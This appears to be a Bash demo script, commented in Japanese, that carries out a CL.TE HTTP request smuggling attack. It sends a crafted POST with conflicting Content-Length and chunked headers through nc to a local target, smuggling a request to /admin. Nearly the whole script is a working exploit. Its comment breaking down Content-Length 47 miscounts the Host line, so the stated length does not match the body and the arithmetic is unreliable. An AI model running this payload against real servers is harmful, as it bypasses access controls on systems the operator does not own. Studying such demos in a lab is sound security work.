#!/bin/bash

# HTTP Request Smuggling デモ実行スクリプト（HTTP/1.1）

set -e

TARGET="localhost"
PORT="8080"

print_header() {
  echo ""
  echo "=========================================="
  echo "$1"
  echo "=========================================="
  echo ""
}

print_header "HTTP Request Smuggling デモ: /admin への不正アクセス (CL.TE)"

echo "📝 説明:"
echo "  - Nginx 1.20 は Content-Length を使用（RFC 7230 非準拠）"
echo "  - Backend は Transfer-Encoding: chunked を優先"
echo "  - '0\\r\\n\\r\\n' でチャンク終了と判断"
echo "  - 残りの 'GET /admin' が次のリクエストとして処理される"
echo ""

echo "🚀 攻撃リクエスト送信中..."
echo ""

# Content-Length: 47 の内訳
# 0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n
# = 1+2+2+19+2+17+2+2 = 47 bytes

# Smuggledリクエストを挿入し、3秒後に正常なリクエストを送信
(
  printf 'POST / HTTP/1.1\r\nHost: %s:%s\r\nContent-Length: 47\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n' \
    "$TARGET" "$PORT"
  sleep 3
  printf 'GET / HTTP/1.1\r\nHost: %s:%s\r\n\r\n' "$TARGET" "$PORT"
) | nc "$TARGET" "$PORT"

echo ""
echo "✅ 攻撃完了！Backend のログを確認してください。"
echo "   期待結果: POST /, GET /admin, GET / の3つのリクエストが記録される"
echo "   (最後のGET /のレスポンスとして、/adminの内容が返される)"
